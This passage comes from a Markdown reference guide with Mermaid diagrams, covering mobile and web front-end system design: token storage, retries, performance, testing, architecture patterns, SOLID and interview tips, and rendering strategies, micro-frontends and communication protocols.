| Token | Storage | Why |
|---|---|---|
| Access Token (short-lived) | In-memory (variable) | Least exposure; lost on app termination |
| Refresh Token (long-lived) | iOS Keychain / Android EncryptedSharedPreferences | Encrypted by OS; protected from other apps |
| **Never store in** | UserDefaults / SharedPreferences (unencrypted) | Accessible in device backups, unprotected |

---

## 12. Retry Policies & Resilience

### Retry Decision Flow

```mermaid
flowchart TD
    REQ(["API Request"]) --> FAIL{"Request\nfailed?"}
    FAIL -->|"No"| DONE(["Success"])
    FAIL -->|"Yes"| CLASSIFY{"Error type?"}

    CLASSIFY -->|"5xx (server error)\n429 (rate limited)\nNetwork timeout"| RETRY["Retry eligible"]
    CLASSIFY -->|"4xx (client error)\n400, 401, 403, 404"| NORETRY["Do NOT retry\n(fix the request)"]

    RETRY --> STRAT{"Retry strategy?"}
    STRAT -->|"Simple"| LINEAR["Linear Backoff\nWait: 1s, 2s, 3s, 4s..."]
    STRAT -->|"Recommended"| EXP["Exponential Backoff + Jitter\nWait: 1s, 2s, 4s, 8s + random jitter\nPrevents thundering herd"]

    STRAT -->|"Service consistently failing"| CB["Circuit Breaker\nOpen: stop sending requests\nWait cooling-off period\nHalf-open: test one request\nClose if success"]

    NORETRY --> ERR(["Show user-friendly error"])
    CB -->|"Open state"| FALLBACK(["Return cached data\nor graceful degradation"])

    style DONE fill:#22c55e,color:#fff
    style ERR fill:#ef4444,color:#fff
    style FALLBACK fill:#f59e0b,color:#fff
    style EXP fill:#22c55e,color:#fff
    style CB fill:#8b5cf6,color:#fff
```

### OAuth Token Refresh Retry

```mermaid
sequenceDiagram
    participant APP as Mobile App
    participant API as Backend API
    participant AUTH as Auth Server

    APP->>API: GET /user (with expired access token)
    API-->>APP: 401 Unauthorized

    APP->>AUTH: POST /auth/refresh (refresh token)
    AUTH-->>APP: New access token

    APP->>API: GET /user (with NEW access token)
    API-->>APP: 200 OK + user data
```

---

## 13. Performance & Optimization

### Memory Management

```mermaid
flowchart LR
    subgraph iOS_MEM ["iOS Memory Issues"]
        RC["Retain Cycles\nStrong reference cycles\nin Swift closures\n[weak self] fixes it"]
        PROF["Xcode Instruments\nLeaks instrument\nAllocation graph"]
    end

    subgraph AND_MEM ["Android Memory Issues"]
        CTX["Context Leaks\nHolding Activity reference\nin long-lived objects\n(static fields, singletons)"]
        APROF["Android Studio Profiler\nHeap dumps\nAllocation tracking"]
    end

    style RC fill:#ef4444,color:#fff
    style CTX fill:#ef4444,color:#fff
    style PROF fill:#22c55e,color:#fff
    style APROF fill:#22c55e,color:#fff
```

### CPU & Battery Optimization

| Area | iOS | Android |
|---|---|---|
| **Background tasks** | `BackgroundTasks` framework (`BGTaskScheduler`) | `WorkManager` (guaranteed deferred work) |
| **Power-saving mode** | **App Nap** — reduces background app power | **Doze Mode** — deep sleep when stationary; defers most app activity |
| **Location** | Use `kCLLocationAccuracyReduced` when precision not needed | Use `PRIORITY_BALANCED_POWER_ACCURACY` over `HIGH_ACCURACY` |
| **Target FPS** | 60fps (or 120fps ProMotion) | 60fps; use `RecyclerView` for smooth lists |

### App Startup Optimization

```mermaid
flowchart TD
    LAUNCH(["App Launch"]) --> TYPES{"Launch type"}
    TYPES --> COLD["Cold Start\nProcess not running\nSlowest: load all code"]
    TYPES --> WARM["Warm Start\nProcess alive, Activity destroyed\nFaster: skip app init"]
    TYPES --> HOT["Hot Start\nActivity in backstack\nFastest: just re-display"]

    COLD --> OPT["Optimization strategies:\n1. Defer non-essential init\n2. Lazy load heavy libs\n3. Use app startup library (Android)\n4. Avoid heavy work in didFinishLaunching\n5. Profile with Xcode/Android Studio\n6. Splash screen instead of blank screen"]

    style COLD fill:#ef4444,color:#fff
    style WARM fill:#f59e0b,color:#fff
    style HOT fill:#22c55e,color:#fff
    style LAUNCH fill:#0f172a,color:#fff
    style OPT fill:#0078D4,color:#fff
```

### Rendering & Animation
- **Target 60fps** — each frame budget = 16ms (1000ms ÷ 60)
- **Never do heavy work on the main thread** — I/O, networking, large computation must be async
- **Avoid overdraw** — multiple overlapping views painting the same pixels unnecessarily
- **iOS tools**: Xcode View Debugger, Instruments (Core Animation)
- **Android tools**: Android Studio Layout Inspector, GPU Overdraw visualization

---

## 14. Observability & Testing

### Testing Pyramid for Mobile

```mermaid
flowchart TD
    E2E["E2E Tests\n(Most expensive, slowest)\nDetox, Appium\nFull user journey\nCross-platform"]
    UI_T["UI Tests\n(Simulate user interactions)\niOS: XCUITest, EarlGrey 2.0\nAndroid: Espresso, UI Automator"]
    INT["Integration Tests\n(Modules working together)\nTest data flow between layers"]
    UNIT["Unit Tests\n(Fastest, cheapest)\niOS: XCTest\nAndroid: JUnit + Mockito\nTest individual functions"]
    UNIT --> INT --> UI_T --> E2E

    style UNIT fill:#22c55e,color:#fff
    style INT fill:#0078D4,color:#fff
    style UI_T fill:#f59e0b,color:#fff
    style E2E fill:#ef4444,color:#fff
```

### Beta Distribution & Rollout Strategy

```mermaid
flowchart LR
    BUILD["Build"] --> BETA["Beta Distribution\niOS: TestFlight\nAndroid: Google Play\nInternal/Closed/Open test tracks"]
    BETA --> PHASED["Phased Rollout\nRelease to 1% → 5% → 25% → 50% → 100%\nMonitor crash rate + ANR rate\nRollback instantly if metrics spike"]
    PHASED --> GA(["General Availability"])

    style BUILD fill:#0f172a,color:#fff
    style GA fill:#22c55e,color:#fff
    style PHASED fill:#f59e0b,color:#fff
```

### Crash Reporting & Monitoring

| Tool | Use Case |
|---|---|
| **Firebase Crashlytics** | Crash reporting + stack traces + user impact |
| **Sentry** | Crashes + performance monitoring + error tracking |
| **Datadog / New Relic** | APM + mobile performance metrics |
| **Xcode Instruments** | On-device profiling (memory, CPU, network) |
| **Android Studio Profiler** | CPU, memory, network, energy profiling |

---

## 15. Privacy & Security

### Security Layers

```mermaid
flowchart TD
    subgraph DataInTransit ["Data In Transit"]
        TLS["HTTPS / TLS 1.3\nEncrypts all network traffic\nPrevents man-in-the-middle\nCertificate pinning for extra security"]
    end

    subgraph DataAtRest ["Data At Rest"]
        ENC["Device Encryption\n(enabled by default on modern iOS/Android)\nKeychain / EncryptedSharedPreferences\nfor sensitive app data"]
    end

    subgraph CodeSec ["Code Security"]
        OBF["Obfuscation\nAndroid: R8 / ProGuard\niOS: Swift native (less needed)\nMakes reverse engineering harder"]
        INT["Code Integrity\nCode signing (both platforms)\nApp Store / Play Store verification"]
    end

    subgraph Compliance ["Privacy Compliance"]
        GDPR["GDPR (EU)\nUser consent, data access rights\nRight to be forgotten\nData portability"]
        CCPA["CCPA (California)\nOpt-out of data sale\nDisclosure of data collected"]
        STORE["App Store / Play Store Policies\nPrivacy manifests (iOS 17+)\nData safety section (Android)"]
    end

    style TLS fill:#22c55e,color:#fff
    style ENC fill:#0078D4,color:#fff
    style OBF fill:#8b5cf6,color:#fff
    style GDPR fill:#ef4444,color:#fff
    style CCPA fill:#ef4444,color:#fff
```

### Privacy Best Practices

| Practice | Why it matters |
|---|---|
| **Minimize data collection** | Less data = less breach risk + easier GDPR compliance |
| **Minimum permissions** | Request only permissions needed for core function. Camera app shouldn't need contacts. |
| **Clear data retention policy** | Define how long you keep data; delete on user request |
| **Certificate pinning** | Prevents MITM even if a CA is compromised — pin the server's cert in the app |
| **Jailbreak/root detection** | Compromised devices bypass OS-level security; detect and warn/restrict |

---

## 16. App-Wide Architecture Patterns

### Pattern Evolution

```mermaid
flowchart LR
    MVC["MVC\n(1979 — original)\nModel-View-Controller\nFat controller problem"] -->
    MVP["MVP\n(1990s)\nModel-View-Presenter\nPassive view, testable"] -->
    MVVM["MVVM\n(2005)\nModel-View-ViewModel\nTwo-way binding,\nUI / business logic split"] -->
    MVI["MVI\n(2016)\nModel-View-Intent\nUnidirectional data flow\nImmutable state"] -->
    CLEAN["Clean Architecture\n(Robert Martin)\nConcentric layers\nDependency rule:\nouter depends on inner"]

    style MVC fill:#ef4444,color:#fff
    style MVP fill:#f59e0b,color:#fff
    style MVVM fill:#0078D4,color:#fff
    style MVI fill:#8b5cf6,color:#fff
    style CLEAN fill:#22c55e,color:#fff
```

### VIPER Architecture (Mobile)

```mermaid
flowchart LR
    V["View\nDisplays UI\nPassive — no logic\nDelegates user events\nto Presenter"] <--> P["Presenter\nPrepares data for View\nReceives View events\nCalls Interactor\nHandles presentation logic"]
    P <--> I["Interactor\nBusiness logic\nFetches / processes data\nCalls entities\nUse case layer"]
    I <--> E["Entity\nData models only\nNo business logic\nPure data structures"]
    P <--> R["Router\nNavigation logic\nCreates next screen\nInjects dependencies"]

    style V fill:#0078D4,color:#fff
    style P fill:#8b5cf6,color:#fff
    style I fill:#22c55e,color:#fff
    style E fill:#1e40af,color:#fff
    style R fill:#f59e0b,color:#fff
```

### Clean Architecture Layers

```mermaid
flowchart TD
    subgraph Outer ["Outer Layer — Infrastructure"]
        UI["UI / Views\n(React, SwiftUI, Compose)"]
        DB["Database\n(Room, Core Data, SQLite)"]
        NET["Network\n(Retrofit, URLSession)"]
    end

    subgraph Middle ["Interface Adapters"]
        CTRL["Controllers / Presenters / ViewModels"]
        REPO["Repository Implementations"]
        MAP["Data Mappers (DTO → Domain)"]
    end

    subgraph Inner ["Application Business Logic"]
        UC["Use Cases\n(app-specific business rules)"]
    end

    subgraph Core ["Core — Domain"]
        ENT["Entities\n(enterprise business rules)\nRarely change"]
    end

    Outer --> Middle --> Inner --> Core
    Note["Dependency Rule:\nouter depends on inner\nINNER NEVER knows about outer"]

    style UI fill:#ef4444,color:#fff
    style ENT fill:#22c55e,color:#fff
    style UC fill:#0078D4,color:#fff
    style Note fill:#f59e0b,color:#fff
```

### Pattern Comparison

| Pattern | Best For | Key Benefit | Key Con |
|---|---|---|---|
| **MVC** | Small apps, rapid prototyping | Simple, well-known | Fat controller; View+Model coupling |
| **MVP** | Medium apps, high testability | Pure passive View | Fat Presenter risk |
| **MVVM** | Apps with complex UI state, reactive data | Two-way binding; ViewModel survives rotation | Overkill for simple screens |
| **MVI** | Predictable state machines, Redux-style | Immutable state; easy to debug/test | More boilerplate; learning curve |
| **VIPER** | Large iOS apps with multiple teams | Maximum separation of concerns | Heavy boilerplate |
| **Clean Architecture** | Enterprise apps, long-lived codebases | Framework-agnostic core; highly testable | High initial complexity |

---

## 17. GoF Design Patterns

### Pattern Taxonomy

```mermaid
flowchart TD
    GOF["Gang of Four\nDesign Patterns (23)"] --> CREAT["Creational\n(Object Creation)"]
    GOF --> STRUCT["Structural\n(Composition)"]
    GOF --> BEHAV["Behavioral\n(Communication)"]

    CREAT --> S["Singleton\nFactory Method\nAbstract Factory\nBuilder\nPrototype"]
    STRUCT --> ST["Facade\nAdapter\nDecorator\nProxy\nComposite\nBridge\nFlyweight"]
    BEHAV --> B["Observer\nStrategy\nCommand\nChain of Responsibility\nMediator\nMemento\nInterpreter\nVisitor\nTemplate Method\nIterator\nState"]

    style GOF fill:#0f172a,color:#fff
    style CREAT fill:#0078D4,color:#fff
    style STRUCT fill:#8b5cf6,color:#fff
    style BEHAV fill:#22c55e,color:#fff
```

### Most Common Mobile Patterns

| Pattern | Category | Mobile Use Case | Example |
|---|---|---|---|
| **Singleton** | Creational | Network manager, Logger, Analytics | `NetworkManager.shared`, `Logger.instance` |
| **Builder** | Creational | Complex object construction with optional params | `URLRequest.Builder`, `AlertDialog.Builder` (Android) |
| **Factory** | Creational | Create objects based on type without specifying class | `ViewControllerFactory.make(type:)` |
| **Observer** | Behavioral | Data binding, event handling | `NotificationCenter`, `LiveData`, SwiftUI `@Published` |
| **Strategy** | Behavioral | Swappable algorithm at runtime | Payment strategy (card/PayPal/Apple Pay) |
| **Facade** | Structural | Simplify complex subsystem | `NetworkLayer` hiding URLSession details |
| **Adapter** | Structural | Bridge incompatible interfaces | Wrapping third-party SDK in your own protocol |
| **Decorator** | Structural | Add behavior without subclassing | `UIView` layer decorators, middleware chains |

---

## 18. SOLID Principles for Mobile

### SOLID Quick Reference

```mermaid
flowchart TD
    SOLID["SOLID Principles"] --> SRP["S — Single Responsibility\nA class should have only ONE reason to change\nProblem: Massive ViewController (iOS)\nSolution: Separate networking, parsing, UI logic"]
    SOLID --> OCP["O — Open/Closed\nOpen for extension, closed for modification\nProblem: Endless if/else for cell types\nSolution: Protocol-based configurable cells"]
    SOLID --> LSP["L — Liskov Substitution\nSubtypes must be substitutable for their base\nProblem: Subclass that breaks parent contract\nSolution: Proper protocol conformance"]
    SOLID --> ISP["I — Interface Segregation\nDon't force classes to implement unused methods\nProblem: Huge ChatProtocol\nSolution: Split into smaller focused protocols"]
    SOLID --> DIP["D — Dependency Inversion\nHigh-level modules depend on abstractions\nProblem: ViewController directly imports CoreData\nSolution: FeedProvider protocol — both depend on abstraction"]

    style SRP fill:#0078D4,color:#fff
    style OCP fill:#22c55e,color:#fff
    style LSP fill:#8b5cf6,color:#fff
    style ISP fill:#f59e0b,color:#fff
    style DIP fill:#22c55e,color:#fff
```

### Dependency Injection

```mermaid
flowchart LR
    subgraph Without_DI ["Without DI (Tight Coupling)"]
        VC1["ViewController"] -->|"Creates directly"| CD["CoreData\n(specific implementation)"]
    end

    subgraph With_DI ["With DI (Loose Coupling)"]
        VC2["ViewController"] -->|"Depends on abstraction"| FP["FeedProvider\n(protocol/interface)"]
        FP -->|"Concrete impl injected"| CD2["CoreDataFeedProvider"]
        FP -->|"Test impl injected"| MOCK["MockFeedProvider"]
    end

    style CD fill:#ef4444,color:#fff
    style FP fill:#22c55e,color:#fff
    style CD2 fill:#0078D4,color:#fff
    style MOCK fill:#8b5cf6,color:#fff
```

| DI Tool | Platform | Notes |
|---|---|---|
| Manual DI (constructor injection) | iOS / Android | Best for small apps; explicit, no magic |
| **Swinject** | iOS | Type-safe DI container for Swift |
| **Hilt** | Android | Official Jetpack DI; Dagger under the hood |
| **Dagger** | Android | Compile-time, powerful, steeper learning curve |

---

## 19. Advanced Topics

### On-Device Machine Learning

```mermaid
flowchart LR
    subgraph OnDevice ["On-Device ML"]
        IOS_ML["iOS: Core ML\nPre-trained model .mlmodel\nObjective-C / Swift API\nOptimized for Apple Silicon"]
        AND_ML["Android: TensorFlow Lite\n.tflite model\nKotlin / Java API\nGPU / NPU acceleration"]
    end

    subgraph Benefits ["Benefits vs Cloud ML"]
        PRIV["Privacy: data never leaves device"]
        SPEED["Speed: no network round-trip"]
        OFFLINE["Offline: works without internet"]
    end

    style IOS_ML fill:#0078D4,color:#fff
    style AND_ML fill:#22c55e,color:#fff
    style PRIV fill:#22c55e,color:#fff
    style SPEED fill:#22c55e,color:#fff
    style OFFLINE fill:#22c55e,color:#fff
```

### Advanced Topics Summary

| Topic | iOS | Android | Key Consideration |
|---|---|---|---|
| **On-Device ML** | Core ML | TensorFlow Lite | Model size vs accuracy trade-off |
| **AR** | ARKit | ARCore | Plane detection, anchors, lighting |
| **VR** | Vision Pro (RealityKit) | Cardboard / standalone HMDs | Comfort, motion sickness |
| **Wearables** | WatchKit (watchOS) | Wear OS | Limited display, battery, input |
| **Foldables** | iPad multi-window | WindowSizeClass (Compose) | Seamless layout transitions |
| **Server-Driven UI** | Codable-driven rendering | JSON-driven component tree | Update UI without app update |
| **Cross-Platform** | React Native / Flutter / Xamarin | Same | Trade-off: dev speed vs native feel |
| **i18n** | Localizable.strings, RTL layouts | strings.xml, RTL support | Date/currency/text direction |

---

## 20. Interview Strategy

### RADIO Framework for System Design Interviews

```mermaid
flowchart TD
    R["R — Requirements\n• Functional: What the app does\n• Non-Functional: offline, bandwidth,\n  battery, 60fps, consistency, scale"] --> A
    A["A — Architecture\n• High-level component diagram\n• MVC/MVVM/Clean as starting point\n• Client, API, Controller, Model, View"] --> D
    D["D — Data Model & API\n• Define key data types\n• Choose: REST / GraphQL / WebSocket\n• Design API contracts"] --> I
    I["I — Interface / Optimizations\n• Network: caching, batching, HTTP/2\n• Rendering: lazy load, virtualization\n• App: offline support, pagination"] --> O
    O["O — Observability & Security\n• Logging, crash reporting, metrics\n• Auth, CORS, XSS prevention\n• Privacy compliance"]

    style R fill:#0078D4,color:#fff
    style A fill:#8b5cf6,color:#fff
    style D fill:#22c55e,color:#fff
    style I fill:#f59e0b,color:#fff
    style O fill:#ef4444,color:#fff
```

### Non-Functional Requirements Checklist

| NFR | Questions to ask | Mobile implication |
|---|---|---|
| **Offline mode** | Which features must work offline? What data to cache? | SQLite + sync queue; WorkManager / URLSession background |
| **Bandwidth** | Mobile data costs; slow networks (2G/3G) | Delta updates, image compression, pagination |
| **Battery** | Background location? Push vs polling? | WorkManager batch jobs; avoid wake locks |
| **Scroll performance** | FPS = 60; Long lists? | RecyclerView / LazyColumn; avoid heavy main-thread work |
| **Data consistency** | Strong (chat) or eventual (feed)? | WebSockets for strong; polling/SSE for eventual |
| **Scale** | DAU? Peak load? | Server concerns, but affects caching strategy |
| **Authentication** | Which login methods? Token refresh? | Keychain + refresh token flow |

### Interview Talking Point — Common Red Flags

| Red Flag | Correct Approach |
|---|---|
| "We call the API on the main thread" | Always async; use coroutines / async-await / GCD background queue |
| "We store auth tokens in UserDefaults" | Use Keychain (iOS) or EncryptedSharedPreferences (Android) |
| "We reload all data on every app open" | Cache aggressively; use ETag / TTL; only fetch delta |
| "We request all permissions at launch" | Request permissions just-in-time, when the feature is first used |
| "We use offset pagination for the news feed" | Use cursor pagination for dynamic, frequently-updated datasets |
| "We do heavy computation in cellForRow / onBindViewHolder" | Pre-compute off-screen; main thread for display only |


---

<a id="document-012"></a>
## Source: `deduplication_original_backup_20260705_012106\Description-UI-Architecture-Complete.md`

> Source content follows verbatim. The archived source is the canonical copy.

# UI & Web Architecture — Complete Reference Guide

> Consolidates: Web Rendering Strategies · Micro-frontends · Performance Optimization · Frontend Architecture Patterns · PWA · Headless · EDA · CQRS · BFF · TypeScript · SOLID · Design Patterns · RADIO Framework

---

## Table of Contents

1. [Web Rendering Strategies](#1-web-rendering-strategies)
2. [Micro-frontends & Module Federation](#2-micro-frontends--module-federation)
3. [React Performance Optimization](#3-react-performance-optimization)
4. [Pagination & Rate Limiting](#4-pagination--rate-limiting)
5. [Communication Protocols](#5-communication-protocols)
6. [Frontend Architecture Patterns](#6-frontend-architecture-patterns)
7. [Thick vs Thin Clients](#7-thick-vs-thin-clients)
8. [BFF (Backend for Frontend) Pattern](#8-bff-backend-for-frontend-pattern)
9. [Progressive Web Apps (PWA)](#9-progressive-web-apps-pwa)
10. [Headless Architecture](#10-headless-architecture)
11. [Event-Driven Architecture (EDA)](#11-event-driven-architecture-eda)
12. [CQRS & Event Sourcing](#12-cqrs--event-sourcing)
13. [GoF Design Patterns for Frontend](#13-gof-design-patterns-for-frontend)
14. [SOLID Principles for Web](#14-solid-principles-for-web)
15. [TypeScript Advanced Concepts](#15-typescript-advanced-concepts)
16. [RADIO Interview Framework](#16-radio-interview-framework)
17. [Core Web Vitals & Accessibility](#17-core-web-vitals--accessibility)

---

## 1. Web Rendering Strategies

### Overview
Rendering strategy defines where and when HTML is generated — the decision has major implications for SEO, Time to First Byte (TTFB), interactivity, and server cost.

### Rendering Strategy Taxonomy

```mermaid
flowchart TD
    Q(["When/Where is HTML generated?"]) --> TYPES

    TYPES --> CSR["CSR — Client-Side Rendering\nBrowser downloads empty HTML + JS bundle\nJS runs in browser, fetches data, builds DOM\nFrameworks: React SPA, Vue SPA, Angular SPA\n+++ Rich interactivity, no server reload\n--- Poor SEO (bot may not wait for JS)\n--- Slow initial load (large bundle)\nBest for: Dashboards, admin panels, B2B apps"]

    TYPES --> SSR["SSR — Server-Side Rendering\nServer generates full HTML per request\nBrowser receives ready-to-display HTML\nFrameworks: Next.js, Nuxt.js, Remix\n+++ Excellent SEO, fast TTFB\n--- Server CPU per request\n--- Flash on navigation (full page fetch)\nBest for: Marketing sites, e-commerce product pages"]

    TYPES --> SSG["SSG — Static Site Generation\nHTML generated at BUILD TIME, not request time\nServed from CDN — no server needed at runtime\nFrameworks: Next.js, Gatsby, Astro\n+++ Fastest load (pre-built, CDN-cached)\n--- Stale data (rebuild needed for updates)\nBest for: Blogs, documentation, landing pages"]

    TYPES --> ISR["ISR — Incremental Static Regeneration\nSSG pages revalidated after a TTL expires\nFirst stale request triggers background rebuild\nNext request gets fresh page\nFrameworks: Next.js (revalidate: 60)\n+++ Near-static speed + fresh content\n--- Short window of stale data\nBest for: News sites, product listings, pricing pages"]

    TYPES --> PPR["PPR — Partial Pre-Rendering (Next.js 15)\nStatic shell rendered at build time (CDN-cached)\nDynamic holes filled by Suspense streaming\nCombines SSG speed with SSR dynamism\nFrameworks: Next.js 15+ (experimental)\n+++ Best of both worlds\n--- Very new, limited framework support\nBest for: Product pages with dynamic recommendations"]

    style CSR fill:#f59e0b,color:#fff
    style SSR fill:#0078D4,color:#fff
    style SSG fill:#22c55e,color:#fff
    style ISR fill:#8b5cf6,color:#fff
    style PPR fill:#22c55e,color:#fff
```

### Rendering Performance Comparison

| Strategy | TTFB | FCP | SEO | Hosting cost | Stale risk |
|---|---|---|---|---|---|
| CSR | Fast | Slow (bundle download + JS run) | Poor | Low (static files) | None |
| SSR | Medium | Fast | Excellent | High (server per req) | None |
| SSG | Fast (CDN) | Fast (pre-built) | Excellent | Very low (CDN) | High (rebuild required) |
| ISR | Fast (CDN) | Fast | Excellent | Low | Low (TTL-bounded) |
| PPR | Fast (static shell) | Fast (streaming) | Excellent | Low | Very low |

### Interview Talking Points

| Question | Answer |
|---|---|
| Why does CSR hurt SEO? | Search engine crawlers may not execute JavaScript or may time out before JS builds the DOM. The crawler sees an empty `<div id="root">` instead of real content. SSR or SSG sends complete HTML immediately. |
| When would you choose SSG over SSR? | When content doesn't change per user or per minute. A marketing page, blog post, or documentation site is identical for all users — build it once, cache it at the edge forever. SSR for the same content wastes server CPU on identical work. |
| What problem does ISR solve? | SSG gets stale when data changes. ISR adds a TTL so that after N seconds, the next request triggers a background regeneration — the stale page still serves immediately (no user waits for rebuild), and fresh content is ready on the next subsequent request. |

---

## 2. Micro-frontends & Module Federation

### Overview
Micro-frontends apply microservices principles to the frontend — splitting a monolithic frontend into independently deployable UI applications owned by different teams.

### Micro-frontend Architecture

```mermaid
flowchart TD
    SHELL["Shell / Container App\n(App host — bootstraps the MFE runtime)\nOwns global nav, auth, routing\nDeploys independently"]

    SHELL --> CATALOG["Catalog MFE\n(Team A)\nProduct browsing + search\nReact 18 + TypeScript\nDeployed on its own schedule"]

    SHELL --> CART["Cart MFE\n(Team B)\nShopping cart + checkout\nReact 18 + TypeScript\nOwns /cart and /checkout routes"]

    SHELL --> AUTH_MFE["Auth MFE\n(Team C)\nLogin, Register, Profile\nAngular 17\nExposes LoginWidget component"]

    SHELL --> SHARED["Shared Lib\n(Design System + Utils)\nButton, Typography, Icons\nPublished to NPM or CDN\nVersioned explicitly"]

    style SHELL fill:#0f172a,color:#fff
    style CATALOG fill:#0078D4,color:#fff
    style CART fill:#22c55e,color:#fff
    style AUTH_MFE fill:#8b5cf6,color:#fff
    style SHARED fill:#f59e0b,color:#fff
```

### Module Federation (Webpack 5)

```mermaid
flowchart LR
    subgraph HOST ["Host App (Shell)"]
        IMPORT["import('cartApp/Cart')\nDynamic remote import at runtime\nNo rebuild of host needed\nwhen remote updates"]
    end

    subgraph REMOTE ["Remote App (Cart MFE)"]
        EXPOSE["exposes: { './Cart': CartComponent }\nPublishes a component\nas a remote module\n\nshared: ['react', 'react-dom']\nSingleton shared deps\navoid duplicate React instances"]
    end

    HOST -->|"Fetches remoteEntry.js at runtime"| REMOTE

    style HOST fill:#0078D4,color:#fff
    style REMOTE fill:#22c55e,color:#fff
```

### MFE Communication Patterns

| Method | How | Best For |
|---|---|---|
| **Custom Events** | `document.dispatchEvent(new CustomEvent('cart:updated', {detail}))` | Decoupled cross-MFE events |
| **Shared State** | Redux store in shared lib + MFEs subscribe | Complex shared state (prefer to minimize) |
| **URL / Query Params** | Each MFE reads URL; navigation triggers updates | Deep-linkable state, shallow integration |
| **Props / Callbacks** | Shell passes down to MFE components | Simple parent→child data passing |
| **Event Bus** | Pub/sub singleton (`mitt`, `RxJS Subject`) | Type-safe event routing |

### MFE Trade-offs

| Pro | Con |
|---|---|
| Teams deploy independently — no release train | Multiple React instances if shared deps not configured correctly |
| Each team owns their tech stack | Consistent UX harder across teams (use design system) |
| Fault isolation — one MFE crash doesn't kill shell | Higher complexity: CI/CD, versioning, contract testing |
| Scale teams horizontally | Increased initial bundle load (multiple entry points) |

---

## 3. React Performance Optimization

### Re-render Prevention

```mermaid
flowchart TD
    RERENDER(["Unnecessary Re-render Problem"]) --> Q{"What to use?"}

    Q -->|"Memoize component (skip re-render\nwhen props unchanged)"| MEMO["React.memo()\nWraps a function component\nShallow-compares props\nSkip re-render if props same"]

    Q -->|"Memoize a function reference\n(stable ref between renders)"| UCB["useCallback(fn, [deps])\nReturns same fn reference\nuntil deps change\nPrevents child re-renders\nfrom inline fn prop"]

    Q -->|"Memoize a computed value\n(expensive calculation)"| UM["useMemo(() => expensive(), [deps])\nRe-computes only when deps change\nDon't use for simple values"]

    style MEMO fill:#0078D4,color:#fff
    style UCB fill:#22c55e,color:#fff
    style UM fill:#8b5cf6,color:#fff
    style RERENDER fill:#ef4444,color:#fff
```

### Code Splitting & Lazy Loading

```mermaid
flowchart LR
    INITIAL["Initial Page Load"] --> SPLIT{"Without Code Split"}
    SPLIT -->|"Download"| GIANT["Single 5MB bundle\n(all routes, all components)\nUser waits for ALL code\nbefore seeing anything"]

    INITIAL --> LAZY{"With Lazy Loading"}
    LAZY -->|"Download"| SMALL["Small entry bundle\n(just what's needed now)"]
    SMALL -->|"User navigates to /admin"| CHUNK["Admin chunk downloaded\nonly when needed"]

    style GIANT fill:#ef4444,color:#fff
    style SMALL fill:#22c55e,color:#fff
    style CHUNK fill:#22c55e,color:#fff
```

### Tree Shaking
Tree shaking eliminates dead code from JavaScript bundles at build time.

```mermaid
flowchart LR
    SOURCE["Source Code:\nimport { formatDate } from 'utils'\n\nutils.js exports 50 functions\nOnly formatDate is used"] --> BUNDLER["Bundler (Webpack / Rollup / esbuild)\nStatic analysis of import graph\nIdentifies used exports"]
    BUNDLER --> OUTPUT["Bundle: only formatDate included\nOther 49 functions removed (dead code)\nRequires ES Modules (import/export)\nNOT CommonJS (require)"]

    style SOURCE fill:#f59e0b,color:#fff
    style OUTPUT fill:#22c55e,color:#fff
```

### API Caching

| Tool | Approach | Best For |
|---|---|---|
| **React Query (TanStack Query)** | `useQuery` — automatic stale-while-revalidate, retry, background refetch | REST APIs with cache invalidation |
| **SWR** | `useSWR` — stale-while-revalidate pattern, lightweight | Simple data fetching with auto-revalidation |
| **Apollo Client** | GraphQL-specific; normalized in-memory cache | GraphQL APIs; complex data dependencies |
| **RTK Query** | Redux Toolkit's built-in data fetching + caching | Apps already using Redux |

---

## 4. Pagination & Rate Limiting

### Pagination Strategies

```mermaid
flowchart TD
    PAG(["Pagination Strategy"]) --> LO["Limit-Offset\nGET /items?limit=20&offset=40\nSimple, widely supported\nCON: slow for large offsets (DB scans all rows)\nCON: duplicates if rows inserted while paging"]

    PAG --> CB["Cursor-Based\nGET /items?cursor=eyJpZCI6MTIzfQ==\nOpaque token (base64 of last-seen ID/timestamp)\nPRO: O(log N) — uses index efficiently\nPRO: stable — inserts/deletes don't shift pages\nBest for: infinite scroll, social feeds"]

    PAG --> PB["Page-Based\nGET /items?page=3&pageSize=20\nSame as offset (page * size = offset)\nFamiliar UX: 'Page 1 of 50'\nSame cons as offset"]

    style LO fill:#f59e0b,color:#fff
    style CB fill:#22c55e,color:#fff
    style PB fill:#f59e0b,color:#fff
```

### Debounce vs Throttle

```mermaid
flowchart LR
    subgraph DEBOUNCE ["Debounce — 'Wait for silence'"]
        D1["User typing: a...an...and...andr...\nEach keystroke resets a timer\nCallback fires ONLY when user\nstops typing for N ms\nUse case: search autocomplete\nType 'android' → one API call"]
    end

    subgraph THROTTLE ["Throttle — 'Allow max N times per second'"]
        T1["Scroll event fires 100x/second\nThrottle: allow at most once per 100ms\nCallback fires at regular intervals\nUse case: scroll listeners, resize,\nmap pan — steady stream but limited"]
    end

    EVENTS(["High-frequency events\n(typing, scrolling, resizing, mouse move)"]) --> DEBOUNCE
    EVENTS --> THROTTLE

    style D1 fill:#0078D4,color:#fff
    style T1 fill:#22c55e,color:#fff
    style EVENTS fill:#0f172a,color:#fff
```

### Rate Limiting (Server-Side)

| Algorithm | How it works | Best for |
|---|---|---|
| **Fixed Window** | Counter resets every N seconds; reject if limit exceeded | Simple APIs; cheap to implement |
| **Sliding Window** | Count requests in a rolling time window | More accurate; prevents boundary bursts |
| **Token Bucket** | Tokens refill at rate R; each request consumes one | Burst-friendly; AWS API Gateway uses this |
| **Leaky Bucket** | Requests processed at fixed rate; excess queued/dropped | Smooth, predictable output rate |

---

## 5. Communication Protocols

### Protocol Decision Tree

```mermaid
flowchart TD
    NEED(["Frontend communication need"]) --> Q1{"Request type?"}

    Q1 -->|"Simple request-response"| REST_C["REST / HTTP\nGET POST PUT DELETE\nStateless, simple, cacheable\nJSON + HTTP/1.1 or HTTP/2"]

    Q1 -->|"Query with flexible fields"| GQL_C["GraphQL\nSingle endpoint /graphql\nClient defines shape of response\nNo over-fetching"]

    Q1 -->|"Real-time server push"| Q2{"Bi-directional?"}

    Q2 -->|"Server → Client only\n(notifications, feeds)"| SSE_C["Server-Sent Events\ntext/event-stream\nAuto-reconnect\nSimpler than WebSockets\nHTTP/2 multiplexed"]

    Q2 -->|"Full bi-directional\n(chat, gaming)"| WS_C["WebSockets\nPersistent TCP upgrade\nws:// or wss://\nFull-duplex"]

    Q1 -->|"Service-to-service\n(BFF calling backend)"| GRPC_C["gRPC\nHTTP/2 + Protobuf\nStrongly typed contracts\nHigh throughput, low latency\nNot browser-native (needs grpc-web)"]

    style REST_C fill:#0078D4,color:#fff
